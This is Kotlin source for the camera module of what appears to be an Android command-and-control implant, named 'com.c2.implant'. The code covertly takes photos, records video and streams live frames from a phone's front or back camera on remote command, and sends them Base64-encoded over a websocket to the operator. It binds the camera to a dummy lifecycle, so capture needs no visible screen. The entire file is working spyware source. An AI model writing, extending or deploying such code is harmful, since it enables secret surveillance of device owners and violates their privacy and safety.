package com.c2.implant.features.camera

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.Matrix
import android.os.Build
import android.util.Base64
import android.util.Log
import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageAnalysis
import androidx.camera.core.ImageCapture
import androidx.camera.core.ImageCaptureException
import androidx.camera.core.ImageProxy
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.camera.video.FileOutputOptions
import androidx.camera.video.Quality
import androidx.camera.video.QualitySelector
import androidx.camera.video.Recorder
import androidx.camera.video.Recording
import androidx.camera.video.VideoCapture
import androidx.camera.video.VideoRecordEvent
import androidx.core.content.ContextCompat
import com.c2.implant.ImplantService
import com.c2.implant.core.J
import com.c2.implant.net.WsClient
import com.google.common.util.concurrent.ListenableFuture
import kotlinx.serialization.json.JsonArray
import kotlinx.serialization.json.JsonObject
import java.io.File
import java.nio.ByteBuffer
import java.util.concurrent.CountDownLatch
import java.util.concurrent.ExecutorService
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean

class CameraManager private constructor(private val ctx: Context) {

    private val mainExec = ContextCompat.getMainExecutor(ctx)
    private val camExec: ExecutorService = Executors.newSingleThreadExecutor()
    private val sendExec: ExecutorService = Executors.newSingleThreadExecutor()

    @Volatile private var provider: ProcessCameraProvider? = null
    @Volatile private var capture: ImageCapture? = null
    @Volatile private var videoCapture: VideoCapture<Recorder>? = null
    @Volatile private var recording: Recording? = null
    @Volatile private var videoFile: File? = null
    @Volatile private var videoCmdId: String? = null
    @Volatile private var videoCamId = 0

    private val init = AtomicBoolean(false)
    private val capturing = AtomicBoolean(false)
    private val recordingActive = AtomicBoolean(false)
    private val streaming = AtomicBoolean(false)
    @Volatile private var streamAnalysis: ImageAnalysis? = null
    @Volatile private var streamCamId = 0
    @Volatile private var streamQuality = 50
    @Volatile private var streamIntervalMs = 100
    @Volatile private var lastFrameTime = 0L

    init { initProvider() }

    private fun initProvider() {
        camExec.execute {
            try {
                val future: ListenableFuture<ProcessCameraProvider> =
                    ProcessCameraProvider.getInstance(ctx)
                future.addListener({
                    try {
                        provider = future.get()
                        capture = ImageCapture.Builder()
                            .setCaptureMode(ImageCapture.CAPTURE_MODE_MINIMIZE_LATENCY)
                            .setJpegQuality(80)
                            .setFlashMode(ImageCapture.FLASH_MODE_AUTO)
                            .build()
                        init.set(true)
                    } catch (e: Throwable) {
                        Log.e(TAG, "provider init failed", e)
                    }
                }, mainExec)
            } catch (e: Throwable) {
                Log.e(TAG, "getInstance failed", e)
            }
        }
    }

    private fun hasPerm(): Boolean =
        ctx.checkSelfPermission(Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED

    private fun upgradeCameraType() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            try {
                ImplantService.instance?.upgradeFgsType(
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
            } catch (_: Throwable) {}
        }
    }

    private fun releaseCameraType() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            try {
                ImplantService.instance?.releaseType(
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
            } catch (_: Throwable) {}
        }
    }

    private fun unbind() {
        try { provider?.unbindAll() } catch (_: Throwable) {}
    }

    private fun ensureInit(): Boolean {
        if (init.get() && provider != null) return true
        val latch = CountDownLatch(1)
        try {
            val future = ProcessCameraProvider.getInstance(ctx)
            future.addListener({
                try {
                    provider = future.get()
                    capture = ImageCapture.Builder()
                        .setCaptureMode(ImageCapture.CAPTURE_MODE_MINIMIZE_LATENCY)
                        .setJpegQuality(80)
                        .build()
                    init.set(true)
                } catch (_: Throwable) {}
                latch.countDown()
            }, mainExec)
        } catch (_: Throwable) { latch.countDown() }
        try { latch.await(3, TimeUnit.SECONDS) } catch (_: Throwable) {}
        return init.get() && provider != null
    }

    fun captureSingle(camId: Int, cmdId: String?, flashMode: String, quality: String): Boolean {
        if (!hasPerm()) return false
        if (!capturing.compareAndSet(false, true)) return false
        try {
            val fm = when (flashMode) {
                "on" -> ImageCapture.FLASH_MODE_ON
                "off" -> ImageCapture.FLASH_MODE_OFF
                else -> ImageCapture.FLASH_MODE_AUTO
            }
            capture?.flashMode = fm
        } catch (_: Throwable) {}
        val jpegQuality = when (quality) {
            "low" -> 50; "high" -> 100; else -> 80
        }
        upgradeCameraType()
        val finalCamId = camId
        camExec.execute {
            try {
                if (!ensureInit()) {
                    sendError(finalCamId, "camera_init_failed", cmdId)
                    capturing.set(false); releaseCameraType(); return@execute
                }
                doSingleCapture(finalCamId, cmdId, jpegQuality)
            } catch (e: Throwable) {
                sendError(finalCamId, "capture_failed:${e.message}", cmdId)
                capturing.set(false); releaseCameraType()
                mainExec.execute { unbind() }
            }
        }
        return true
    }

    private fun doSingleCapture(camId: Int, cmdId: String?, jpegQuality: Int) {
        val p = provider; val c = capture
        if (p == null || c == null) {
            sendError(camId, "camera_not_ready", cmdId)
            capturing.set(false); releaseCameraType(); return
        }
        val sel = if (camId == 1) CameraSelector.DEFAULT_FRONT_CAMERA
                  else CameraSelector.DEFAULT_BACK_CAMERA
        try { sel.filter(p.availableCameraInfos) }
        catch (_: Throwable) {
            sendError(camId, "camera_unavailable", cmdId)
            capturing.set(false); releaseCameraType(); return
        }
        mainExec.execute {
            try {
                p.unbindAll()
                p.bindToLifecycle(DummyLifecycleOwner.get(), sel, c)
                camExec.execute {
                    try { Thread.sleep(200) } catch (_: Throwable) {}
                    mainExec.execute { takePicture(camId, cmdId, jpegQuality) }
                }
            } catch (e: Throwable) {
                sendError(camId, "bind_failed:${e.message}", cmdId)
                capturing.set(false); releaseCameraType()
                mainExec.execute { unbind() }
            }
        }
    }

    private fun takePicture(camId: Int, cmdId: String?, jpegQuality: Int) {
        val c = capture
        if (c == null) {
            sendError(camId, "capture_not_ready", cmdId)
            capturing.set(false); releaseCameraType(); return
        }
        c.takePicture(mainExec, object : ImageCapture.OnImageCapturedCallback() {
            override fun onCaptureSuccess(image: ImageProxy) {
                if (sendExec.isShutdown) { image.close(); return }
                sendExec.execute {
                    try {
                        val buf: ByteBuffer = image.planes[0].buffer
                        val bytes = ByteArray(buf.remaining()); buf.get(bytes)
                        val rotated = rotateJpeg(bytes, image.imageInfo.rotationDegrees, jpegQuality)
                        sendFrame("cam_frame", rotated, camId, cmdId, isStream = false)
                    } catch (e: Throwable) {
                        sendError(camId, "process_failed", cmdId)
                    } finally {
                        mainExec.execute {
                            try { image.close() } catch (_: Throwable) {}
                            capturing.set(false)
                            unbind()
                            releaseCameraType()
                        }
                    }
                }
            }
            override fun onError(exception: ImageCaptureException) {
                sendError(camId, "capture_error:${exception.message}", cmdId)
                capturing.set(false); releaseCameraType()
                mainExec.execute { unbind() }
            }
        })
    }

    fun startRecording(camId: Int, cmdId: String?): Boolean {
        if (!hasPerm()) return false
        if (!recordingActive.compareAndSet(false, true)) return false
        videoCamId = camId; videoCmdId = cmdId
        upgradeCameraType()
        camExec.execute {
            try {
                if (!ensureInit()) {
                    sendError(camId, "camera_init_failed", cmdId)
                    recordingActive.set(false); releaseCameraType(); return@execute
                }
                val p = provider ?: run {
                    recordingActive.set(false); releaseCameraType(); return@execute }
                val sel = if (camId == 1) CameraSelector.DEFAULT_FRONT_CAMERA
                          else CameraSelector.DEFAULT_BACK_CAMERA
                try { sel.filter(p.availableCameraInfos) }
                catch (_: Throwable) {
                    sendError(camId, "camera_unavailable", cmdId)
                    recordingActive.set(false); releaseCameraType(); return@execute
                }
                val f = File.createTempFile("vid_", ".mp4", ctx.cacheDir)
                videoFile = f
                val rec = Recorder.Builder()
                    .setQualitySelector(QualitySelector.from(Quality.HD))
                    .build()
                val vc = VideoCapture.withOutput(rec)
                mainExec.execute {
                    try {
                        p.unbindAll()
                        p.bindToLifecycle(DummyLifecycleOwner.get(), sel, vc)
                        videoCapture = vc
                        val opts = FileOutputOptions.Builder(f).build()
                        recording = vc.output
                            .prepareRecording(ctx, opts)
                            .start(mainExec) { ev ->
                                if (ev is VideoRecordEvent.Finalize) {
                                    val fin = ev
                                    mainExec.execute { unbind() }
                                    if (!fin.hasError()) {
                                        sendVideoFile(camId, cmdId)
                                    } else {
                                        sendError(camId, "record_failed", cmdId)
                                        recordingActive.set(false)
                                        releaseCameraType()
                                        f.delete(); videoFile = null
                                    }
                                }
                            }
                        emitVideoStatus(camId, "recording", cmdId)
                    } catch (e: Throwable) {
                        sendError(camId, "bind_failed:${e.message}", cmdId)
                        recordingActive.set(false); releaseCameraType()
                        f.delete(); videoFile = null
                    }
                }
            } catch (e: Throwable) {
                sendError(camId, "start_record_failed:${e.message}", cmdId)
                recordingActive.set(false); releaseCameraType()
                videoFile?.delete(); videoFile = null
            }
        }
        return true
    }

    fun stopRecording(cmdId: String?): Boolean {
        if (!recordingActive.get()) return false
        val r = recording
        if (r == null) {
            recordingActive.set(false); releaseCameraType()
            videoFile?.delete(); videoFile = null
            mainExec.execute { unbind() }
            sendError(videoCamId, "recording_not_started", cmdId)
            return false
        }
        try { r.stop() } catch (e: Throwable) {
            Log.w(TAG, "recording.stop threw", e)
        }
        return true
    }

    private fun sendVideoFile(camId: Int, cmdId: String?) {
        sendExec.execute {
            try {
                val f = videoFile
                if (f == null || !f.exists()) {
                    sendError(camId, "video_missing", cmdId)
                    recordingActive.set(false); releaseCameraType(); return@execute
                }
                val bytes = f.readBytes()
                sendFrame("cam_frame", bytes, camId, cmdId, isStream = false,
                    extraKind = "video", extraName = f.name)
                emitVideoStatus(camId, "stopped", cmdId)
            } catch (e: Throwable) {
                sendError(camId, "send_video_failed:${e.message}", cmdId)
            } finally {
                recordingActive.set(false); releaseCameraType()
                videoFile?.delete(); videoFile = null
            }
        }
    }

    fun startStream(camId: Int, cmdId: String?, quality: Int, intervalMs: Int): Boolean {
        if (!hasPerm()) return false
        if (!streaming.compareAndSet(false, true)) return false
        if (recordingActive.get()) { streaming.set(false); return false }
        streamCamId = camId
        streamQuality = if (quality in 1..100) quality else 50
        streamIntervalMs = if (intervalMs > 33) intervalMs else 100
        lastFrameTime = 0L
        upgradeCameraType()
        camExec.execute {
            if (!ensureInit()) {
                sendError(camId, "camera_init_failed", cmdId)
                streaming.set(false); releaseCameraType(); return@execute
            }
            val p = provider
            if (p == null) {
                sendError(camId, "camera_unavailable", cmdId)
                streaming.set(false); releaseCameraType(); return@execute
            }
            val sel = if (camId == 1) CameraSelector.DEFAULT_FRONT_CAMERA
                      else CameraSelector.DEFAULT_BACK_CAMERA
            try { sel.filter(p.availableCameraInfos) }
            catch (_: Throwable) {
                sendError(camId, "camera_unavailable", cmdId)
                streaming.set(false); releaseCameraType(); return@execute
            }
            val analysis = ImageAnalysis.Builder()
                .setBackpressureStrategy(ImageAnalysis.STRATEGY_KEEP_ONLY_LATEST)
                .build()
            streamAnalysis = analysis
            analysis.setAnalyzer(camExec) { image ->
                try {
                    if (!streaming.get()) { image.close(); return@setAnalyzer }
                    val now = System.currentTimeMillis()
                    if (now - lastFrameTime < streamIntervalMs) { image.close(); return@setAnalyzer }
                    lastFrameTime = now
                    val jpeg = imageToJpeg(image, streamQuality)
                    if (jpeg != null) sendFrame("cam_frame", jpeg, camId, cmdId, isStream = true)
                } catch (_: Throwable) {
                } finally {
                    try { image.close() } catch (_: Throwable) {}
                }
            }
            mainExec.execute {
                if (!streaming.get()) {
                    unbind(); streamAnalysis = null; releaseCameraType(); return@execute
                }
                try {
                    p.unbindAll()
                    p.bindToLifecycle(DummyLifecycleOwner.get(), sel, analysis)
                    emitStreamStatus(camId, "streaming", cmdId)
                } catch (e: Throwable) {
                    sendError(camId, "stream_bind_failed:${e.message}", cmdId)
                    streaming.set(false); releaseCameraType()
                }
            }
        }
        return true
    }

    fun stopStream(cmdId: String?): Boolean {
        if (!streaming.compareAndSet(true, false)) return false
        val prev = streamCamId
        mainExec.execute {
            unbind(); streamAnalysis = null; releaseCameraType()
        }
        emitStreamStatus(prev, "stopped", cmdId)
        streamCamId = -1
        return true
    }

    fun getCameraList(): JsonObject {
        val list = mutableListOf<JsonObject>()
        val p = provider
        if (p != null) {
            try {
                CameraSelector.DEFAULT_FRONT_CAMERA.filter(p.availableCameraInfos)
                list.add(J.obj().put("id", 1).put("name", "Front").build())
            } catch (_: Throwable) {}
            try {
                CameraSelector.DEFAULT_BACK_CAMERA.filter(p.availableCameraInfos)
                list.add(J.obj().put("id", 0).put("name", "Back").build())
            } catch (_: Throwable) {}
        }
        if (list.isEmpty()) {
            list.add(J.obj().put("id", 0).put("name", "Back").build())
            list.add(J.obj().put("id", 1).put("name", "Front").build())
        }
        return J.obj()
            .put("cam_list", true)
            .put("list", JsonArray(list))
            .put("hasPermission", hasPerm())
            .build()
    }

    private fun emitStreamStatus(camId: Int, status: String, cmdId: String?) {
        try {
            val o = J.obj()
                .put("stream", true)
                .put("status", status)
                .put("cam_id", camId)
                .put("ts", System.currentTimeMillis())
            if (cmdId != null) o.put("cmd_id", cmdId)
            WsClient.get()?.send("cam_stream_status", o.build())
        } catch (_: Throwable) {}
    }

    private fun emitVideoStatus(camId: Int, status: String, cmdId: String?) {
        try {
            val o = J.obj()
                .put("video", true)
                .put("status", status)
                .put("cam_id", camId)
                .put("ts", System.currentTimeMillis())
            if (cmdId != null) o.put("cmd_id", cmdId)
            WsClient.get()?.send("cam_video_status", o.build())
        } catch (_: Throwable) {}
    }

    private fun sendError(camId: Int, error: String, cmdId: String?) {
        try {
            val o = J.obj()
                .put("error", error)
                .put("cam_id", camId)
                .put("ts", System.currentTimeMillis())
            if (cmdId != null) o.put("cmd_id", cmdId)
            WsClient.get()?.send("cam_frame", o.build())
        } catch (_: Throwable) {}
    }

    private fun sendFrame(event: String, bytes: ByteArray, camId: Int, cmdId: String?,
                          isStream: Boolean, extraKind: String? = null,
                          extraName: String? = null) {
        try {
            val o = J.obj()
                .put("cam_id", camId)
                .put("seq", System.currentTimeMillis())
                .put("ts", System.currentTimeMillis())
                .put("size", bytes.size)
                .put("data", Base64.encodeToString(bytes, Base64.NO_WRAP))
            if (extraKind != null) o.put("kind", extraKind)
            if (extraName != null) o.put("name", extraName)
            if (cmdId != null) o.put("cmd_id", cmdId)
            WsClient.get()?.send(event, o.build())
        } catch (e: Throwable) {
            Log.e(TAG, "sendFrame failed", e)
        }
    }

    private fun imageToJpeg(image: ImageProxy, quality: Int): ByteArray? {
        return try {
            val buf: ByteBuffer = image.planes[0].buffer
            val nv21 = ByteArray(buf.remaining()); buf.get(nv21)
            val bmp = BitmapFactory.decodeByteArray(nv21, 0, nv21.size) ?: return null
            val rotated = rotateBitmap(bmp, image.imageInfo.rotationDegrees)
            val out = java.io.ByteArrayOutputStream()
            rotated.compress(Bitmap.CompressFormat.JPEG, quality, out)
            if (rotated !== bmp) try { bmp.recycle() } catch (_: Throwable) {}
            try { rotated.recycle() } catch (_: Throwable) {}
            out.toByteArray()
        } catch (e: Throwable) { null }
    }

    private fun rotateBitmap(bmp: Bitmap, degrees: Int): Bitmap {
        if (degrees == 0) return bmp
        return try {
            val m = Matrix(); m.postRotate(degrees.toFloat())
            Bitmap.createBitmap(bmp, 0, 0, bmp.width, bmp.height, m, true)
        } catch (_: Throwable) { bmp }
    }

    private fun rotateJpeg(bytes: ByteArray, degrees: Int, quality: Int): ByteArray {
        return try {
            val bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.size) ?: return bytes
            val rotated = rotateBitmap(bmp, degrees)
            val out = java.io.ByteArrayOutputStream()
            rotated.compress(Bitmap.CompressFormat.JPEG, quality, out)
            if (rotated !== bmp) try { bmp.recycle() } catch (_: Throwable) {}
            try { rotated.recycle() } catch (_: Throwable) {}
            out.toByteArray()
        } catch (_: Throwable) { bytes }
    }

    fun shutdown() {
        capturing.set(false); streaming.set(false); streamAnalysis = null
        if (recordingActive.compareAndSet(true, false)) {
            try { recording?.stop() } catch (_: Throwable) {}
            recording = null
            videoFile?.delete(); videoFile = null
        }
        try { DummyLifecycleOwner.get().pause() } catch (_: Throwable) {}
        unbind()
        DummyLifecycleOwner.reset()
        try { camExec.shutdown() } catch (_: Throwable) {}
        try { sendExec.shutdown() } catch (_: Throwable) {}
    }

    companion object {
        private const val TAG = "ImplantCam"
        @Volatile private var inst: CameraManager? = null

        @Synchronized
        fun get(ctx: Context): CameraManager {
            val i = inst ?: CameraManager(ctx.applicationContext).also { inst = it }
            return i
        }
    }
}